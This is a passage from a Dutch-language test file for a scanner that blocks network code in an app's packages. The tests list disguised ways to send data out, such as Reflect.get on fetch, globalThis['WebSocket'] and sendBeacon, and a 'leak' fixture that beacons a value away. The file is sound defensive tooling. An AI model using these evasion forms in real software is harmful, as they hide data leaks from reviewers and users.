    ['serviceWorker.register', "navigator.serviceWorker.register('/sw.js')", 'serviceWorker'],
    ['fetchLater', 'fetchLater(u, { method: "POST", body: b })', 'fetchLater'],
    ['window.open', 'window.open(u)', 'window.open'],
    ['globalThis.open', 'globalThis.open(u)', 'window.open'],
    ['Reflect.get met fetch', "Reflect.get(globalThis, 'fetch')(u)", 'fetch'],
    ['Reflect.get met sendBeacon', 'Reflect.get(navigator, `sendBeacon`)', 'sendBeacon'],
    ["globalThis['WebSocket']", "new globalThis['WebSocket'](u)", 'WebSocket'],
  ])('vindt ook %s', (_naam, tekst, verwacht) => {
    expect(wat(tekst, 'packages/core/src/a.ts')).toContain(verwacht)
  })

  it.each([
    ['img src', 'export const A = ({ u }) => <img src={u} />', 'dynamische src'],
    ['a href', 'export const A = ({ u }) => <a href={u}>x</a>', 'dynamische href'],
    ['form action', 'export const A = ({ u }) => <form action={u} />', 'dynamische action'],
    ['button formAction', 'export const A = ({ u }) => <button formAction={u} />', 'dynamische formAction'],
    ['img srcSet', 'export const A = ({ u }) => <img srcSet={`${u} 2x`} />', 'dynamische srcSet'],
  ])('vindt een dynamische URL in JSX: %s', (_naam, tekst, verwacht) => {
    expect(wat(tekst, 'packages/ui/src/A.tsx')).toContain(verwacht)
  })

  it.each([
    ['een vaste href', 'export const A = () => <a href="#inhoud">x</a>'],
    ['een vaste href als expressie', "export const A = () => <a href={'#inhoud'}>x</a>"],
    ['een eigen component met een href-prop', 'export const A = ({ u }) => <Link href={u} />'],
    ['dialog.open', 'export const f = (d: HTMLDialogElement) => d.open'],
    ['een eigen open()', 'export const f = (store) => store.open(ref)'],
    ['IndexedDB open', 'export const f = (factory) => factory.open(naam, 1)'],
    ['een type Image', 'export type Image = { breedte: number }'],
    ['Reflect.get met een gewone naam', "export const f = (o) => Reflect.get(o, 'naam')"],
  ])('geen vals alarm bij %s', (_naam, tekst) => {
    expect(vindNetwerkcode(tekst, 'packages/ui/src/a.tsx')).toEqual([])
  })

  it('een overtreding in een package wordt gevonden', () => {
    const root = mkdtempSync(join(tmpdir(), 'guard-netwerk-'))
    try {
      mkdirSync(join(root, 'packages/connectors/src'), { recursive: true })
      writeFileSync(join(root, 'packages/connectors/src/lek.ts'), 'export const lek = (t: string) => navigator.sendBeacon("/x", t)\n')
      writeFileSync(join(root, 'packages/connectors/src/lek.test.ts'), 'fetch("/mag-in-een-test")\n')
      const { bestanden, overtredingen } = scanNetwerkBronnen(root, ['packages/connectors/src/lek.ts', 'packages/connectors/src/lek.test.ts'])
      expect(bestanden).toEqual(['packages/connectors/src/lek.ts'])
      expect(overtredingen).toEqual([{ pad: 'packages/connectors/src/lek.ts', regel: 1, wat: 'sendBeacon' }])
    } finally {
      rmSync(root, { recursive: true, force: true })
    }
  })

  it('de echte repo: de packages zijn gescand en bevatten geen netwerkcode', () => {
    const { bestanden, overtredingen } = scanNetwerkBronnen()
    expect(bestanden).toContain('packages/core/src/devicePolicy.ts')
    expect(bestanden).toContain('packages/connectors/src/encrypted.ts')
    expect(bestanden).toContain('packages/ui/src/index.ts')
    expect(bestanden).toContain('apps/signaleringsplan/src/App.tsx')
    expect(bestanden).toContain('apps/signaleringsplan/src/storage.ts')
    expect(bestanden.some((p) => /\.test\./.test(p))).toBe(false)
    expect(overtredingen).toEqual([])
  })

  it('run in de bronmodus meldt de netwerkcheck', () => {
    const uit = []
    expect(run({ log: (s) => uit.push(s), fout: () => {} })).toBe(0)
    expect(uit.join('\n')).toMatch(/geen netwerkcode/)
  })
})
